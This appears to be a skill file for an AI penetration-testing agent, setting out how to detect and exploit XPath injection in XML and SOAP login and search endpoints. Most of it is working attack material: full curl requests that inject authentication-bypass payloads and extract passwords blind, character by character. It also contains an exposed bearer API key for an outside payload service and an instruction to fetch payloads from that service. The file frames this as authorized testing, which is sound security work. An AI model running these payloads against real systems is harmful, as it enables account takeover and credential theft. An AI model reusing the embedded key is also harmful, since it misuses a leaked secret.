---
name: xpath-injection
description: "Detect and exploit XPath injection in XML-based data stores and authentication systems using boolean-based, error-based, and out-of-band techniques."
---

## When to use

Use after loading the owning family playbook: [injection and SSRF family](../../injection-ssrf/SKILL.md).
Apply when the application uses XML data stores or SOAP/XML-based services.
Use when user input flows into XPath queries (login, search, lookup).
Target authentication forms, search endpoints, and XML API filters.
Do not use when the backend clearly uses SQL/NoSQL and no XML processing is present.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Endpoint inventory of XML-processing or SOAP-based services.
- Known XML/SOAP structure from WSDL, XSD, or error messages.
- Baseline request and response for valid queries.
- An owned account for authenticated tests.
- Evidence storage with redaction rules.
- Error verbosity level (does the app return XPath errors?).

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world XPath injection payloads:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"XPATH Injection","limit":5}'
```

## Procedure

1. **Identify XPath-processed inputs.** Look for XML search, SOAP login, and filter endpoints.
2. **Test for error-based detection.** Inject a single quote `'` and look for XPath error messages.
3. **Test boolean-based — always true.** Inject `' or '1'='1` and compare response to baseline.
4. **Test boolean-based — always false.** Inject `' or '1'='2` and confirm it matches baseline failure.
5. **Test authentication bypass.** Inject `' or '1'='1' or '` in both username and password fields.
6. **Test string extraction — string-length.** Inject `' or string-length(//user[1]/password)>0 or '` for blind extraction.
7. **Test string extraction — substring.** Inject `' or substring(//user[1]/password,1,1)='a' or '` to extract character by character.
8. **Test node enumeration.** Inject `' or count(//user)>0 or '` to discover node counts.
9. **Test comment injection.** Use `<!--` to comment out trailing XPath.
10. **Test SOAP-specific injection.** Manipulate XML body elements that feed into XPath.
11. **Run negative control.** Confirm normal input produces expected results.
12. **Assess data exposure.** Determine what nodes and attributes are extractable.
13. **Cap extraction.** Stop after proving extraction of one sensitive field.
14. **Trace the source.** Identify the XPath query pattern from error messages.
15. **Hand off.** Return to parent family, then to triage-validation.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Error-based detection — single quote

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin'\''","password":"test"}' \
  "https://TARGET/api/login"
```

### Boolean true — auth bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"username\":\"' or '1'='1\",\"password\":\"' or '1'='1\"}" \
  "https://TARGET/api/login"
```

### Boolean false — negative control

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"username\":\"' or '1'='2\",\"password\":\"test\"}" \
  "https://TARGET/api/login"
```

### Blind extraction — string-length probe

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"username\":\"' or string-length(//user[1]/password)>0 or '\",\"password\":\"x\"}" \
  "https://TARGET/api/login"
```

### Blind extraction — substring character

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"username\":\"' or substring(//user[1]/password,1,1)='a' or '\",\"password\":\"x\"}" \
  "https://TARGET/api/login"
```

## Evidence requirements

- Baseline response for valid and invalid inputs.
- Boolean true vs false differential confirming injection.
- Error message containing XPath syntax clues (if error-based).
- At least one extracted value proving data access.
- Negative control with normal input.

## Outputs and hand-off

Produce a finding note with:
- The vulnerable parameter and endpoint.
- Boolean differential or error-based evidence.
- Extracted data sample (one field, redacted if sensitive).
- XPath query pattern inferred from behavior.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into mass data extraction.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- OWASP XPath Injection: https://owasp.org/www-community/attacks/XPATH_Injection
